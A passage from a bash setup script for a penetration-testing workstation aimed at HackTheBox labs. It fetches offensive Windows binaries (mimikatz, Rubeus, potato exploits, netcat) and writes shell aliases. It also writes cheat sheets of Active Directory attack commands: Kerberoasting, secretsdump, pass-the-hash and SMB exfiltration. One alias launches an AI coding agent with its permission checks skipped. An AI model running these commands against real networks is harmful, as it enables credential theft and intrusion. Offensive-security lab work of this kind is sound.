        || log_warn "setcap on ligolo proxy failed — run it with sudo"
fi

# ============================================
# PHASE 10.5: BINARY EXPLOITATION SETUP
# ============================================
log_section "Phase 10.5: Binary Exploitation Tools"

# pwndbg — official installer, system-wide. It provides a standalone `pwndbg`
# command (its own bundled GDB + Python env), so it doesn't fight GEF for
# ~/.gdbinit: `gdb` = GEF, `pwndbg` = pwndbg.
# (Older versions ran the git repo's setup.sh as root, which configured root's
# gdb rather than the user's.)
if command_exists pwndbg; then
    log_skip "pwndbg already installed"
else
    log_info "Installing pwndbg (official installer)..."
    if curl --proto '=https' --tlsv1.2 -LsSf https://install.pwndbg.re | sh -s -- -t pwndbg-gdb 2>&1 | tee -a "$LOG_FILE"; then
        command_exists pwndbg && log_success "pwndbg installed" || log_warn "pwndbg installer finished but 'pwndbg' is not on PATH"
    else
        log_warn "pwndbg install failed — see https://pwndbg.re/stable/setup"
    fi
fi

# gef — GDB Enhanced Features, the default plugin for plain `gdb`
GEF_INIT="$USER_HOME/.gdbinit-gef.py"
if [[ ! -s "$GEF_INIT" ]]; then
    log_info "Downloading GEF (GDB Enhanced Features)..."
    if curl -fsSL --retry 3 https://gef.blah.cat/py -o "$GEF_INIT"; then
        chown "$USERNAME":"$USERNAME" "$GEF_INIT"
        log_success "GEF downloaded"
    else
        rm -f "$GEF_INIT"
        log_warn "Failed to download GEF (non-critical)"
    fi
else
    log_skip "GEF already downloaded"
fi
if [[ -s "$GEF_INIT" ]] && ! grep -q "gdbinit-gef.py" "$USER_HOME/.gdbinit" 2>/dev/null; then
    # Drop any stale pwndbg line from older git-clone installs so the two don't double-load
    [[ -f "$USER_HOME/.gdbinit" ]] && sed -i '/pwndbg\/gdbinit.py/d' "$USER_HOME/.gdbinit"
    echo "source $GEF_INIT" >> "$USER_HOME/.gdbinit"
    chown "$USERNAME":"$USERNAME" "$USER_HOME/.gdbinit"
    log_success "GEF configured as default GDB plugin"
fi

# ============================================
# PHASE 11: WINDOWS BINARIES
# ============================================
log_section "Phase 11: Installing Windows Binaries"

WIN_DIR="$USER_HOME/tools/windows"
mkdir -p "$WIN_DIR"
cd "$WIN_DIR"

# fetch_win <filename> <url> [fallback url]
fetch_win() {
    local name="$1" url
    shift
    if [[ -s "$name" ]]; then
        log_skip "$name already present"
        return 0
    fi
    for url in "$@"; do
        [[ -z "$url" ]] && continue
        if curl -fsSL --retry 3 --connect-timeout 30 "$url" -o "$name" && [[ -s "$name" ]]; then
            log_success "$name downloaded"
            return 0
        fi
    done
    rm -f "$name"
    log_warn "Could not fetch $name (non-critical)"
    return 0
}

# GhostPack tools: Flangvik/SharpCollection is rebuilt from upstream source
# regularly; the r3motecontrol mirror is kept only as a fallback (it's stale).
SHARPCOLL="https://github.com/Flangvik/SharpCollection/raw/master/NetFramework_4.7_Any"
GHOSTPACK_OLD="https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/raw/master"
fetch_win Rubeus.exe     "$SHARPCOLL/Rubeus.exe"     "$GHOSTPACK_OLD/Rubeus.exe"
fetch_win Seatbelt.exe   "$SHARPCOLL/Seatbelt.exe"   "$GHOSTPACK_OLD/Seatbelt.exe"
fetch_win SharpDPAPI.exe "$SHARPCOLL/SharpDPAPI.exe" "$GHOSTPACK_OLD/SharpDPAPI.exe"

# SharpHound — the repo moved from BloodHoundAD to SpecterOps. Must be the CE
# collector (v2.x) to import into BloodHound CE.
if [[ ! -s SharpHound.exe ]]; then
    log_info "Downloading SharpHound (CE)..."
    if gh_release_download "SpecterOps/SharpHound" "SharpHound.*\\.zip$" SharpHound.zip; then
        unzip -q -o SharpHound.zip -x '*.pdb' 2>/dev/null || log_warn "Unzip had issues"
        rm -f SharpHound.zip
        [[ -s SharpHound.exe ]] && log_success "SharpHound.exe downloaded" || log_warn "SharpHound.exe not found after extraction"
    fi
else
    log_skip "SharpHound.exe already present"
fi

# PowerView (archived upstream, still the reference; powerview.py is installed via pipx for use from Linux)
fetch_win PowerView.ps1 "https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1"

# nc.exe — Netcat for Windows
fetch_win nc.exe "https://github.com/int0x33/nc.exe/raw/master/nc64.exe"

# chisel.exe — TCP/UDP tunnel for Windows targets (release ships .zip now, .gz before)
if [[ ! -s chisel.exe ]]; then
    if gh_release_download "jpillora/chisel" "windows_amd64\\.(zip|gz)$" /tmp/chisel_win.pkg; then
        if unzip -tq /tmp/chisel_win.pkg &>/dev/null; then
            unzip -q -o -j /tmp/chisel_win.pkg '*.exe' -d /tmp/chisel_win_x 2>/dev/null \
                && mv -f /tmp/chisel_win_x/*.exe chisel.exe 2>/dev/null || true
            rm -rf /tmp/chisel_win_x
        else
            gunzip -c /tmp/chisel_win.pkg > chisel.exe 2>/dev/null || true
        fi
        rm -f /tmp/chisel_win.pkg
        [[ -s chisel.exe ]] && log_success "chisel.exe downloaded" || { rm -f chisel.exe; log_warn "chisel.exe extraction failed"; }
    fi
else
    log_skip "chisel.exe already present"
fi

# ligolo-ng Windows agent (downloaded in Phase 10) — keep a copy with the other Windows tools
[[ -s "$USER_HOME/tools/ligolo-ng/agent.exe" ]] && cp -n "$USER_HOME/tools/ligolo-ng/agent.exe" ligolo-agent.exe 2>/dev/null || true

# Certify.exe — ADCS exploitation, from our own fork (Jamie-loring/Certify-2.0)
fetch_win Certify.exe "https://raw.githubusercontent.com/Jamie-loring/Certify-2.0/main/Certify.exe"

# KrbRelayUp.exe — no prebuilt releases; compile from source if needed
log_skip "KrbRelayUp.exe — no prebuilt releases available, compile from source if needed"

# Potatoes / token impersonation
fetch_win PrintSpoofer64.exe "https://github.com/itm4n/PrintSpoofer/releases/latest/download/PrintSpoofer64.exe"
fetch_win GodPotato-NET4.exe "$(gh_release_asset BeichenDream/GodPotato 'NET4[.]exe$')"

# RunasCs — run as another user with known creds (HTB staple for lateral moves)
if [[ ! -s RunasCs.exe ]]; then
    if gh_release_download "antonioCoco/RunasCs" "RunasCs\\.zip$" /tmp/RunasCs.zip; then
        unzip -q -o -j /tmp/RunasCs.zip "*.exe" "*.ps1" -d . 2>/dev/null || true
        rm -f /tmp/RunasCs.zip
        [[ -s RunasCs.exe ]] && log_success "RunasCs.exe downloaded" || log_warn "RunasCs.exe extraction failed"
    fi
else
    log_skip "RunasCs.exe already present"
fi

# mimikatz — credential extraction (pre-compiled)
if [[ ! -s mimikatz.exe ]]; then
    log_info "Downloading mimikatz..."
    if gh_release_download "gentilkiwi/mimikatz" "mimikatz_trunk\\.zip$" /tmp/mimikatz.zip; then
        unzip -q -o -j /tmp/mimikatz.zip "x64/mimikatz.exe" -d . 2>/dev/null || true
        rm -f /tmp/mimikatz.zip
        [[ -s mimikatz.exe ]] && log_success "mimikatz.exe downloaded" || { log_warn "mimikatz.exe extraction failed"; rm -f mimikatz.exe; }
    fi
else
    log_skip "mimikatz.exe already present"
fi

chown -R "$USERNAME":"$USERNAME" "$WIN_DIR"
cd /

# ============================================
# PHASE 12: CUSTOM ENVIRONMENT FILE
# ============================================
log_section "Phase 12: Creating Custom Environment with QoL Aliases"

cat > "$USER_HOME/.shellshock_env" << 'EOFENV'
# ============================================
# SHELLSHOCK ENVIRONMENT
# Quality of Life aliases and shortcuts
# ============================================

# Go configuration
export GOROOT=/usr/local/go
export GOPATH=$HOME/go
export PATH=$GOROOT/bin:$GOPATH/bin:$PATH

# pipx tools (nxc, certipy, impacket *.py, penelope, ...) and Claude Code live
# in ~/.local/bin. Don't rely on `pipx ensurepath` having edited the right rc file.
[[ ":$PATH:" == *":$HOME/.local/bin:"* ]] || export PATH="$HOME/.local/bin:$PATH"

# ============================================
# IMPACKET SHORTCUTS (no more "impacket-" prefix!)
# ============================================
# Works with either the distro's impacket-scripts (impacket-secretsdump) or the
# pipx install (secretsdump.py). Samba's real `smbclient` is NOT shadowed —
# use `impacket-smbclient`/`smbclient.py` for the impacket one.
for _imp in secretsdump GetNPUsers GetUserSPNs smbserver psexec wmiexec dcomexec \
            atexec smbexec GetADUsers GetADComputers getTGT getST ticketer lookupsid \
            reg rpcdump samrdump addcomputer dacledit owneredit rbcd findDelegation \
            changepasswd ntlmrelayx mssqlclient; do
    if command -v "impacket-$_imp" &>/dev/null; then
        alias "$_imp=impacket-$_imp"
    elif command -v "$_imp.py" &>/dev/null; then
        alias "$_imp=$_imp.py"
        alias "impacket-$_imp=$_imp.py"
    fi
done
command -v impacket-smbclient &>/dev/null || { command -v smbclient.py &>/dev/null && alias impacket-smbclient='smbclient.py'; }
unset _imp

# ============================================
# TOOL SHORTCUTS
# ============================================
alias responder='sudo python3 ~/tools/repos/Responder/Responder.py'
alias gettgtpkinit='python3 ~/tools/repos/PKINITtools/gettgtpkinit.py'
alias getnthash='python3 ~/tools/repos/PKINITtools/getnthash.py'
alias gets4uticket='python3 ~/tools/repos/PKINITtools/gets4uticket.py'
alias gMSADumper='python3 ~/tools/repos/gMSADumper/gMSADumper.py'
alias linpeas='~/tools/scripts/linpeas.sh'
alias winpeas='~/tools/scripts/winpeas.exe'
alias pspy='~/tools/scripts/pspy64'
command -v john &>/dev/null || alias john='/usr/sbin/john'
alias ferox='feroxbuster'
alias ligolo='~/tools/ligolo-ng/proxy -selfcert'
alias mitm6='sudo ~/.local/bin/mitm6'

# BloodHound CE (Docker). First run prints the admin password — save it.
bh-up() {
    local cli=~/tools/bloodhound/bloodhound-cli
    [[ -x "$cli" ]] || { echo "bloodhound-cli not found in ~/tools/bloodhound"; return 1; }
    (cd ~/tools/bloodhound && if [[ -f ~/.config/bhce/docker-compose.yml ]]; then "$cli" up; else "$cli" install; fi)
    echo "BloodHound CE: http://localhost:8080/ui/login (user: admin; lost password? bh-resetpwd)"
}
alias bh-down='(cd ~/tools/bloodhound && ./bloodhound-cli down)'
alias bh-resetpwd='(cd ~/tools/bloodhound && ./bloodhound-cli resetpwd)'

# Kerberos clock skew (KRB_AP_ERR_SKEW): sync this box's clock to the DC.
# chrony is paused so it doesn't drag the clock back; `clockrestore` undoes it.
# For a per-command fix without touching the system clock, use faketime:
#   faketime '2026-01-01 12:00:00' getTGT.py ...
clocksync() {
    if [[ -z "$1" ]]; then
        echo "Usage: clocksync <dc-ip>"
        return 1
    fi
    sudo systemctl stop chrony 2>/dev/null
    sudo ntpdate "$1" || sudo ntpdate -u "$1"
}
alias clockrestore='sudo systemctl start chrony && sudo chronyc makestep'

# ============================================
# HTB WORKFLOW
# ============================================
export HTB_ENGAGEMENTS="$HOME/engagements"
export HTB_ENGAGEMENTS_CIPHER="$HOME/.engagements.cipher"

# A per-directory vault only exists as a fallback for systems without whole-disk
# encryption (see Phase 4) — these helpers auto-detect which case applies, so
# htb-new/htb/htb-list work with zero friction when whole-disk crypto already
# has ~/engagements covered.
_engagements_vault_exists() {
    [[ -f "$HTB_ENGAGEMENTS_CIPHER/gocryptfs.conf" ]]
}

_engagements_fde() {
    lsblk -o TYPE -rn 2>/dev/null | grep -qx crypt
}

# "No vault" only means "fine" when whole-disk encryption is actually on.
# Otherwise warn loudly every time — don't let a failed vault setup hide.
_engagements_ready() {
    if _engagements_vault_exists; then
        mountpoint -q "$HTB_ENGAGEMENTS"
        return
    fi
    _engagements_fde || echo -e "\033[0;31m[!] ~/engagements is NOT encrypted (no whole-disk encryption, no vault). Fix: gocryptfs -init ~/.engagements.cipher\033[0m" >&2
    return 0
}

# Unlock the encrypted engagements vault (prompts for passphrase); no-op if
# this system relies on whole-disk encryption instead
unlock-engagements() {
    if ! _engagements_vault_exists; then
        if _engagements_fde; then
            echo "No per-directory vault on this system (already whole-disk encrypted)."
        else
            echo "No vault and NO whole-disk encryption — ~/engagements is plaintext."
            echo "Create the vault: gocryptfs -init ~/.engagements.cipher  (move any existing files out of ~/engagements first)"
        fi
        return 0
    fi
    if mountpoint -q "$HTB_ENGAGEMENTS"; then
        echo "Engagements vault already unlocked."
        return 0
    fi
    gocryptfs "$HTB_ENGAGEMENTS_CIPHER" "$HTB_ENGAGEMENTS"
}

# Lock (unmount) the encrypted engagements vault
lock-engagements() {
    if ! _engagements_vault_exists; then
        if _engagements_fde; then
            echo "No per-directory vault on this system (already whole-disk encrypted)."
        else
            echo "No vault and NO whole-disk encryption — ~/engagements is plaintext."
            echo "Create the vault: gocryptfs -init ~/.engagements.cipher  (move any existing files out of ~/engagements first)"
        fi
        return 0
    fi
    if mountpoint -q "$HTB_ENGAGEMENTS"; then
        fusermount -u "$HTB_ENGAGEMENTS" && echo "Engagements vault locked."
    else
        echo "Engagements vault is not unlocked."
    fi
}

# Create new HTB engagement directory
htb-new() {
    if ! _engagements_ready; then
        echo "Engagements vault is locked. Run 'unlock-engagements' first."
        return 1
    fi
    if [[ -z "$1" ]]; then
        echo "Usage: htb-new <machine-name>"
        return 1
    fi
    local machine="$1"
    mkdir -p "$HTB_ENGAGEMENTS/$machine"/{nmap,loot,exploit,www}
    cd "$HTB_ENGAGEMENTS/$machine"
    echo "Created engagement: $machine"
    echo "Subdirectories: nmap/ loot/ exploit/ www/"
}

# Quick navigate to engagement
htb() {
    if ! _engagements_ready; then
        echo "Engagements vault is locked. Run 'unlock-engagements' first."
        return 1
    fi
    if [[ -z "$1" ]]; then
        cd "$HTB_ENGAGEMENTS"
    else
        cd "$HTB_ENGAGEMENTS/$1" 2>/dev/null || echo "Engagement not found: $1"
    fi
}

# List all engagements
htb-list() {
    if ! _engagements_ready; then
        echo "Engagements vault is locked. Run 'unlock-engagements' first."
        return 1
    fi
    ls -1 "$HTB_ENGAGEMENTS" 2>/dev/null || echo "No engagements yet"
}

# ============================================
# NETWORK & RECON
# ============================================

# Quick ping sweep
sweep() {
    if [[ -z "$1" ]]; then
        echo "Usage: sweep <subnet> (e.g., sweep 10.10.10.0/24)"
        return 1
    fi
    nmap -sn "$1" -oG - | grep "Up" | cut -d ' ' -f 2
}

# Quick port scan
portscan() {
    if [[ -z "$1" ]]; then
        echo "Usage: portscan <target>"
        return 1
    fi
    nmap -p- -T4 --min-rate 1000 "$1"
}

# ============================================
# WEB ENUMERATION
# ============================================
# Quick directory brute-force
dirscan() {
    if [[ -z "$1" ]]; then
        echo "Usage: dirscan <url>"
        return 1
    fi
    gobuster dir -u "$1" -w ~/wordlists/SecLists/Discovery/Web-Content/common.txt -t 50
}

# ============================================
# FILE SERVING
# ============================================
# Quick HTTP server
serve() {
    local port="${1:-8000}"
    python3 -m http.server "$port"
}

# HTTP server that also accepts uploads (curl -F files=@loot.zip http://IP:8000/upload)
upserve() {
    local port="${1:-8000}"
    uploadserver "$port"
}

# Quick SMB server
smbserve() {
    local share="${1:-share}"
    local path="${2:-.}"
    impacket-smbserver "$share" "$path" -smb2support
}

# ============================================
# ARCHIVE EXTRACTION
# ============================================
extract() {
    if [[ ! -f "$1" ]]; then
        echo "Error: '$1' is not a valid file"
        return 1
    fi

    case "$1" in
        *.tar.bz2)   tar xjf "$1"     ;;
        *.tar.gz)    tar xzf "$1"     ;;
        *.tar.xz)    tar xJf "$1"     ;;
        *.bz2)       bunzip2 "$1"     ;;
        *.rar)       unrar e "$1"     ;;
        *.gz)        gunzip "$1"      ;;
        *.tar)       tar xf "$1"      ;;
        *.tbz2)      tar xjf "$1"     ;;
        *.tgz)       tar xzf "$1"     ;;
        *.zip)       unzip -q "$1"    ;;
        *.Z)         uncompress "$1"  ;;
        *.7z)        7z x "$1"        ;;
        *)
            echo "Error: '$1' cannot be extracted"
            return 1
            ;;
    esac
    echo "✓ Extracted: $1"
}

# ============================================
# SYSTEM ALIASES
# ============================================
alias ls='ls --color=auto'
alias ll='ls -lah'
alias la='ls -A'
alias l='ls -CF'
alias grep='grep --color=auto'
alias egrep='egrep --color=auto'
alias fgrep='fgrep --color=auto'
alias c='clear'
alias cc='claude --dangerously-skip-permissions'
alias h='history'
alias hg='history | grep'
alias ..='cd ..'
alias ...='cd ../..'
alias ....='cd ../../..'
alias home='cd $HOME'
alias ~='cd ~'

# ============================================
# NETWORK/RECON ALIASES
# ============================================
alias myip='ip -br -c addr show | grep UP'
alias ports='ss -tulanp'
alias listening='ss -tulpn'
alias vpncheck='ip addr show tun0 2>/dev/null || echo "No VPN connected"'
alias htbip='ip addr show tun0 2>/dev/null | grep -oP "inet \K[\d.]+"'

# ============================================
# FILE OPERATIONS
# ============================================
alias df='df -h'
alias du='du -h'
alias free='free -h'
alias mkdir='mkdir -pv'
alias mount='mount | column -t'
alias path='echo -e ${PATH//:/\\n}'
alias now='date +"%Y-%m-%d_%H-%M-%S"'

# ============================================
# TEXT PROCESSING
# ============================================
alias less='less -R'
alias diff='diff --color=auto'
alias count='wc -l'

# ============================================
# PROCESS MANAGEMENT
# ============================================
alias psg='ps aux | grep -v grep | grep -i -e VSZ -e'
alias topcpu='ps aux --sort=-%cpu | head -11'
alias topmem='ps aux --sort=-%mem | head -11'

# ============================================
# GIT SHORTCUTS
# ============================================
alias gs='git status'
alias ga='git add'
alias gc='git commit'
alias gp='git push'
alias gl='git log --oneline --graph --decorate'
alias gd='git diff'

# ============================================
# PYTHON/TOOLS
# ============================================
alias python='python3'
alias pip='pip3'
alias venv='python3 -m venv'

# ============================================
# COMPRESSION
# ============================================
alias tarc='tar -czvf'
alias tarx='tar -xzvf'
alias tart='tar -tzvf'

# ============================================
# PERMISSIONS
# ============================================
alias chmod-x='chmod +x'
alias chown-me='sudo chown -R $USER:$USER'

# ============================================
# SAFETY ALIASES
# ============================================
alias rm='rm -i'
alias cp='cp -i'
alias mv='mv -i'
alias ln='ln -i'
alias chown='chown --preserve-root'
alias chmod='chmod --preserve-root'
alias chgrp='chgrp --preserve-root'
EOFENV

# Add to bash config only
if [[ -f "$USER_HOME/.bashrc" ]] && ! grep -q ".shellshock_env" "$USER_HOME/.bashrc"; then
    cat >> "$USER_HOME/.bashrc" << 'EOF'

# ShellShock environment
[[ -f ~/.shellshock_env ]] && source ~/.shellshock_env
EOF
    log_info "Added ShellShock env to .bashrc"
fi

# ============================================
# PHASE 13: DOCUMENTATION & SUPPLEMENTAL SCRIPTS
# ============================================
log_section "Phase 13: Documentation & Supplemental Scripts"

# Create documentation directory
DOCS_DIR="$USER_HOME/Desktop/SHELLSHOCK-DOCS"
log_info "Creating docs directory: $DOCS_DIR"
mkdir -p "$DOCS_DIR"
chown -R "$USERNAME":"$USERNAME" "$DOCS_DIR"
chmod 755 "$DOCS_DIR"
log_success "Docs directory ready"

# ALIASES.txt
log_info "Creating ALIASES.txt..."
cat > "$DOCS_DIR/ALIASES.txt" << 'EOFDOC'
# ShellShock - Aliases & Shortcuts

## SYSTEM ALIASES
```bash
# Navigation
ll                    # ls -lah (detailed list)
la                    # ls -A (show hidden)
..                    # cd ..
...                   # cd ../..
....                  # cd ../../..
home                  # cd $HOME

# History
h                     # history
hg                    # history | grep

# Display
c                     # clear
grep                  # grep --color=auto
less                  # less -R (color support)
diff                  # diff --color=auto

# System info
myip                  # Show network interfaces
ports                 # Show all listening ports
listening             # Show listening services
df                    # df -h (human readable)
free                  # free -h (human readable)
path                  # Show PATH one per line
now                   # Current timestamp

# Process management
psg                   # ps aux | grep
topcpu                # Top CPU consumers
topmem                # Top memory consumers

# Files
mkdir                 # mkdir -pv (create parents, verbose)
count                 # wc -l (line count)
extract               # Universal archive extractor

# Compression
tarc                  # tar create (tar -czvf)
tarx                  # tar extract (tar -xzvf)
tart                  # tar list (tar -tzvf)

# Permissions
chmod-x               # chmod +x (make executable)
chown-me              # sudo chown -R $USER:$USER

# Safety (interactive prompts)
rm                    # rm -i
cp                    # cp -i
mv                    # mv -i
```

## GIT SHORTCUTS
```bash
gs                    # git status
ga                    # git add
gc                    # git commit
gp                    # git push
gl                    # git log (pretty format)
gd                    # git diff
```

## PYTHON SHORTCUTS
```bash
python                # python3
pip                   # pip3
serve [port]          # python3 -m http.server (default 8000)
upserve [port]        # HTTP server with upload endpoint
venv                  # python3 -m venv
```

## NETWORK SHORTCUTS
```bash
vpncheck              # Check if VPN connected
htbip                 # Show HTB VPN IP (tun0)
```

---

**Version:** ShellShock
EOFDOC
echo "**Created:** $(date)" >> "$DOCS_DIR/ALIASES.txt"
log_success "ALIASES.txt created"

# HTB-WORKFLOW.txt
log_info "Creating HTB-WORKFLOW.txt..."
cat > "$DOCS_DIR/HTB-WORKFLOW.txt" << 'EOFDOC'
# ShellShock - HTB Workflow

## HTB ENGAGEMENT FUNCTIONS
```bash
unlock-engagements    # Unlock the encrypted ~/engagements vault (prompts for passphrase)
lock-engagements      # Lock (unmount) the vault when you're done
htb-new <machine>     # Create new engagement structure
htb <machine>         # Navigate to engagement directory
htb-list              # List all engagements
```

## ENCRYPTION AT REST

`~/engagements` (loot, creds, hashes) is always encrypted at rest, one of two ways:

- Whole-disk LUKS, set up at OS-install time (see autoinstall/preseed-luks.cfg
  in the repo). Transparent — nothing to unlock, it's covered by your boot
  passphrase. This is what install.sh detected on this box if the lines above
  say "Whole-disk encryption ... detected".
- Otherwise, a gocryptfs-encrypted vault just for ~/engagements, ciphertext in
  ~/.engagements.cipher. Run `unlock-engagements` at the start of each session
  (prompted for the passphrase set during install) — `htb-new`, `htb`, and
  `htb-list` refuse to run while it's locked, so nothing gets written as
  plaintext. Run `lock-engagements` when you're done to unmount it again.

Either way, `unlock-engagements`/`lock-engagements`/`htb-new`/`htb`/`htb-list`
are safe to run — they auto-detect which case applies.

## DIRECTORY STRUCTURE

When you create a new engagement with `htb-new`, the following structure is created:
```
~/engagements/<machine>/
├── nmap/             # Port scans and enumeration
├── loot/             # Credentials, hashes, sensitive files
├── exploit/          # Exploit scripts and payloads
└── www/              # Files to serve via HTTP
```

## RECON SHORTCUTS
```bash
sweep 10.10.10.0/24         # Quick ping sweep of network
portscan 10.10.10.50        # Fast TCP port scan
dirscan http://target.com   # Directory/file bruteforce
```

## FILE SERVING
```bash
serve 8000              # Start Python HTTP server on port 8000
smbserve share .        # Start SMB server sharing current directory
```

## WORKFLOW EXAMPLE
```bash
# 1. Unlock the vault (once per session)
unlock-engagements

# 2. Create new engagement
htb-new example

# 3. Navigate to it (auto-created)
cd ~/engagements/example

# 4. Initial scan
portscan 10.10.10.50 | tee nmap/quick.txt

# 5. Full enumeration
nmap -sCV -p- 10.10.10.50 -oA nmap/full

# 6. Start serving tools
cd www
serve 8000

# 7. Store credentials as you find them
echo "admin:P@ssw0rd" >> ../loot/creds.txt

# 8. When done, lock the vault
lock-engagements
```

---

**Version:** ShellShock
EOFDOC
echo "**Created:** $(date)" >> "$DOCS_DIR/HTB-WORKFLOW.txt"
log_success "HTB-WORKFLOW.txt created"

# IMPACKET.txt
log_info "Creating IMPACKET.txt..."
cat > "$DOCS_DIR/IMPACKET.txt" << 'EOFDOC'
# ShellShock - Impacket Shortcuts

## SHORTCUTS AVAILABLE

All Impacket tools can be called WITHOUT the `impacket-` prefix:
```bash
secretsdump domain/user:pass@target
GetNPUsers domain/ -usersfile users.txt
GetUserSPNs domain/user:pass -dc-ip IP
psexec domain/user:pass@target
wmiexec domain/user:pass@target
smbserver share . -smb2support
```

## FULL TOOL LIST

### Credential Harvesting
- secretsdump
- GetNPUsers
- GetUserSPNs
- getTGT
- getST

### Remote Execution
- psexec
- wmiexec
- dcomexec
- atexec
- smbexec

### Enumeration
- GetADUsers
- GetADComputers
- lookupsid
- rpcdump
- samrdump
- reg

### SMB
- impacket-smbclient (plain `smbclient` stays Samba's client)
- smbserver

### Kerberos
- ticketer

## COMMON USAGE EXAMPLES

### AS-REP Roasting (no credentials)
```bash
GetNPUsers domain.local/ -usersfile users.txt -format hashcat -outputfile hashes.txt
```

### Kerberoasting (need valid creds)
```bash
GetUserSPNs domain.local/user:pass -dc-ip 10.10.10.1 -request -outputfile kerberoast.txt
```

### Dump all domain credentials
```bash
secretsdump domain.local/admin:pass@10.10.10.1
```

### Pass-the-Hash execution
```bash
psexec -hashes :nthash domain.local/admin@10.10.10.1
wmiexec -hashes :nthash domain.local/admin@10.10.10.1
```

### SMB server for exfiltration
```bash
smbserver share . -smb2support -username user -password pass
```

### Enumerate domain users
```bash
GetADUsers -all domain.local/user:pass -dc-ip 10.10.10.1
```

---

**Version:** ShellShock 
EOFDOC
echo "**Created:** $(date)" >> "$DOCS_DIR/IMPACKET.txt"
log_success "IMPACKET.txt created"

# TOOLS.txt
log_info "Creating TOOLS.txt..."
cat > "$DOCS_DIR/TOOLS.txt" << 'EOFDOC'
# ShellShock - Installed Tools

## ACTIVE DIRECTORY

- impacket (pipx) - secretsdump/GetUserSPNs/... (aliased without prefix)
- netexec (nxc, pipx) - Network service exploitation (crackmapexec successor)
- bloodhound-ce-python (pipx) - BloodHound CE collector from Linux
- BloodHound CE - `bh-up` / `bh-down` (Docker, http://localhost:8080)
- bloodyAD - AD privilege escalation framework
- powerview (powerview.py) - PowerView over LDAP, from Linux
- ldapdomaindump - LDAP enumeration
- certipy-ad - Active Directory Certificate Services exploitation
- sprayhound - Password spraying
- kerbrute - Kerberos user enumeration
- pypykatz - Pure-Python mimikatz (parses lsass/memory dumps offline)
- coercer - PetitPotam/DFSCoerce/PrinterBug-style coercion
- donpapi - Domain-wide automated DPAPI secret harvesting
- mitm6 - IPv6 DNS takeover (alias runs it with sudo)
- PKINITtools - gettgtpkinit / getnthash / gets4uticket (~/tools/repos/PKINITtools)
- gMSADumper - gMSA password dumping
- evil-winrm / evil-winrm-py - WinRM shells (the Python one handles Kerberos better)
- krb5-user (kinit/klist), faketime, ntpdate - Kerberos + clock skew (`clocksync <dc-ip>`)

## NETWORK & PIVOTING

- nmap, masscan, rustscan, naabu - Port scanning
- Responder - LLMNR/NBT-NS poisoner (`responder`, runs with sudo)
- chisel - TCP/UDP tunnel (linux binary in ~/tools/scripts, chisel.exe in ~/tools/windows)
- ligolo-ng - TUN-based pivoting: `ligolo` (proxy), agents in ~/tools/ligolo-ng
- xfreerdp - RDP client

## WEB APPLICATION

- httpx, ffuf, gobuster, feroxbuster - Probing and content discovery
- nuclei - Vulnerability scanner
- nikto, whatweb, wpscan - Server / CMS scanners
- sqlmap - SQL injection exploitation
- arjun - HTTP parameter discovery
- git-dumper - Dump exposed .git directories
- cewl - Custom wordlists from a site
- katana - Web crawler
- interactsh-client - OOB interaction detection (free Burp Collaborator)
- playwright + Chromium - Headless browser for XSS-bot/SSRF challenges

## ENUMERATION

- subfinder, dnsx - Subdomain / DNS
- enum4linux-ng (pipx), enum4linux - SMB/LDAP enumeration
- nbtscan, onesixtyone, smbmap, netdiscover
- gf, anew - Pattern matching / dedupe

## SHELLS & FILE TRANSFER

- penelope (pipx) - Auto-upgrading reverse shell handler
- serve [port] - HTTP server; upserve [port] - HTTP server with /upload
- smbserve [share] [path] - impacket SMB server
- metasploit - Exploitation framework

## BINARY EXPLOITATION & RE

- pwntools, ROPgadget, ropper, one_gadget
- gdb + GEF (default), `pwndbg` (standalone command)
- pycryptodome, gmpy2, z3-solver - Crypto challenges
- scapy - Packet crafting

## FORENSICS & STEGANOGRAPHY

- binwalk, foremost, exiftool, pngcheck
- steghide, stegseek, zsteg
- volatility3 (vol) - Memory forensics

## POST-EXPLOITATION

- linPEAS / winPEAS - Privilege escalation scanners
- pspy64 - Linux process monitoring without root (~/tools/scripts/pspy64)

## WINDOWS BINARIES

Located in ~/tools/windows/:

- SharpHound.exe - BloodHound CE collector
- Seatbelt.exe, Rubeus.exe, SharpDPAPI.exe - GhostPack (SharpCollection builds)
- PowerView.ps1 - Active Directory enumeration
- Certify.exe - ADCS certificate exploitation (our Certify-2.0 fork)
- PrintSpoofer64.exe, GodPotato-NET4.exe - Token impersonation / potatoes
- RunasCs.exe - Run processes as another user with known creds
- mimikatz.exe - Credential extraction
- chisel.exe, ligolo-agent.exe - Pivoting agents
- nc.exe - Netcat for Windows

## TOOL SHORTCUTS

```bash
responder              # sudo ~/tools/repos/Responder/Responder.py
gettgtpkinit           # ~/tools/repos/PKINITtools/gettgtpkinit.py
getnthash              # ~/tools/repos/PKINITtools/getnthash.py
gMSADumper             # ~/tools/repos/gMSADumper/gMSADumper.py
linpeas / winpeas      # ~/tools/scripts/
ligolo                 # ~/tools/ligolo-ng/proxy -selfcert
bh-up / bh-down        # BloodHound CE
clocksync <dc-ip>      # fix Kerberos clock skew (clockrestore to undo)
```

## DIRECTORY LAYOUT
```
~/tools/
├── repos/              # Git repositories
│   ├── Responder/
│   ├── PEASS-ng/
│   ├── PKINITtools/
│   ├── gMSADumper/
│   ├── SecLists -> /usr/share/seclists (or a clone)
│   └── PayloadsAllTheThings/
├── scripts/            # Target-side binaries (linpeas, pspy64, chisel)
├── ligolo-ng/          # proxy + agent / agent.exe
├── bloodhound/         # bloodhound-cli
└── windows/            # Windows binaries

~/wordlists/            # Quick-access symlinks + rockyou.txt
└── SecLists/
```

---

**Version:** ShellShock
EOFDOC
echo "**Created:** $(date)" >> "$DOCS_DIR/TOOLS.txt"
log_success "TOOLS.txt created"

# QUICK-START.txt
log_info "Creating QUICK-START.txt..."
cat > "$DOCS_DIR/QUICK-START.txt" << 'EOFDOC'
# ShellShock - Quick Start Examples

## ACTIVE DIRECTORY ATTACK CHAIN

### 1. Initial Enumeration (no creds)
```bash
# Enumerate users via Kerberos
kerbrute userenum -d domain.local users.txt --dc 10.10.10.1

# AS-REP Roasting (users with pre-auth disabled)
GetNPUsers domain.local/ -usersfile users.txt -format hashcat -outputfile asrep.txt

# Crack hashes
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

### 2. With Valid Credentials
```bash
# SMB enumeration
nxc smb 10.10.10.1 -u user -p pass --shares
nxc smb 10.10.10.1 -u user -p pass --users

# Kerberoasting (service accounts)
GetUserSPNs domain.local/user:pass -dc-ip 10.10.10.1 -request -outputfile kerberoast.txt

# BloodHound collection
